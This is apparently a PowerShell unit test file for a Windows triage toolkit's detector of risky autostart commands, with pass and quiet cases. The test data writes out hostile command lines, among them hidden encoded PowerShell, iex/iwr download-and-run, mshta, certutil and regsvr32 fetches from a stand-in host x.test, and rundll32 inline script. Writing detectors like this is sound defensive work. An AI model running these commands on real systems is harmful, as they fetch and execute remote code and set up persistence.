<#
    TATAR Triage Toolkit - autostart command unit tests (Windows edition).

    Get-AutostartCommandRisk judges what an autostart entry (Run / RunOnce
    value, Startup item, scheduled task action) is told to do, apart from the
    folder its program lives in. Get-RiskyAutostartFolder judges the folder;
    an encoded or downloading command run by powershell.exe from System32
    passed it in silence.

    The rule raises High (Review for an encoded command alone), so the quiet cases are pinned as hard as the loud
    ones: Windows' own tasks, updaters, and PowerShell used with -File or
    -ExecutionPolicy must stay silent.

    The functions are lifted out of the collector by text; dot sourcing
    Tatar.ps1 would run a collection.

    Run from the repo root:
        powershell -NoProfile -File tests\Test-AutostartCommand.ps1

    Exit code: 0 = all cases passed, 1 = at least one failed.
#>
#Requires -Version 5.1
param([string]$Collector = (Join-Path $PSScriptRoot '..\Tatar.ps1'))

$ErrorActionPreference = 'Stop'
$pass = 0; $fail = 0
$src = [IO.File]::ReadAllText($Collector)
function Get-FunctionText([string]$Name) {
    $start = $src.IndexOf("function $Name")
    if ($start -lt 0) { return $null }
    $depth = 0; $i = $src.IndexOf('{', $start)
    while ($i -lt $src.Length) {
        if     ($src[$i] -eq '{') { $depth++ }
        elseif ($src[$i] -eq '}') { $depth--; if ($depth -eq 0) { break } }
        $i++
    }
    $src.Substring($start, $i - $start + 1)
}
foreach ($fn in 'Test-RunDialogDownloadRun', 'Get-AutostartCommandRisk') {
    $t = Get-FunctionText $fn
    if (-not $t) { Write-Host "FAIL  $fn not found in the collector" -ForegroundColor Red; exit 1 }
    . ([scriptblock]::Create($t))
}

$enc  = 'runs an encoded PowerShell command'
$dl   = 'downloads code and runs it'
$inl  = 'runs inline script through mshta or rundll32'
$sct  = 'registers a scriptlet from the internet with regsvr32'
$cases = @(
    # loud: encoded commands, every spelling powershell.exe accepts
    @('powershell.exe -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=',                       $enc),
    @('C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA==', $enc),
    @('"C:\Program Files\PowerShell\7\pwsh.exe" -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',             $enc),
    @('powershell -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',                                           $enc),
    @('powershell /enc "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"',                                      $enc),
    # loud: download and run
    @('powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AA== ; iex (iwr http://x.test/p)',          $dl),
    @('powershell -nop -c "iex(New-Object Net.WebClient).DownloadString(''http://x.test/a'')"', $dl),
    @('powershell.exe -c iex (iwr http://x.test/p -UseBasicParsing)',                             $dl),
    @('mshta.exe https://x.test/a.hta',                                                           $dl),
    @('certutil.exe -urlcache -split -f http://x.test/a.exe C:\Users\Public\a.exe',               $dl),
    # loud: inline script, internet scriptlet
    @('mshta "javascript:a=GetObject(''script:http://x.test/a'');close()"',                      $inl),
    @('rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)',                       $inl),
    @('regsvr32 /s /n /u /i:http://x.test/a.sct scrobj.dll',                                      $sct),
    @('regsvr32.exe /i:https://x.test/a.sct scrobj.dll',                                         $sct),
    # quiet: Windows' own task and Run shapes
    @('%windir%\system32\rundll32.exe %windir%\system32\shell32.dll,Options_RunDLL 0',            ''),
    @('%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations',                  ''),
    @('%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -ExecutionPolicy Unrestricted -NonInteractive -NoProfile -WindowStyle Hidden "& %windir%\system32\silcollector.cmd publish"', ''),
    @('C:\Windows\System32\regsvr32.exe /s C:\Windows\System32\msxml3.dll',                      ''),
    # quiet: updaters and ordinary PowerShell use
    @('"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /ua /installsource scheduler',      ''),
    @('C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe /background',                    ''),
    @('powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\backup.ps1',                       ''),
    @('powershell.exe -ep bypass -file "C:\Program Files\Vendor\check.ps1"',                      ''),
    @('pwsh -NoLogo -Command Get-Date',                                                           ''),
    # quiet: near misses
    @('powershell.exe -e short',                                                                  ''),
    @('C:\Tools\encoder.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',                              ''),
    @('notepad.exe C:\notes\javascript-tips.txt',                                                 ''),
    @('',                                                                                         '')
)

foreach ($c in $cases) {
    $got = Get-AutostartCommandRisk $c[0]
    if ($got -ceq $c[1]) { $pass++; Write-Host ("  PASS  [{0}] -> '{1}'" -f $c[0], $got) }
    else { $fail++; Write-Host ("  FAIL  [{0}] expected '{1}' got '{2}'" -f $c[0], $c[1], $got) -ForegroundColor Red }
}

Write-Host ""
Write-Host ("RESULT  passed: {0}  failed: {1}" -f $pass, $fail)
if ($fail -gt 0) { exit 1 }
exit 0
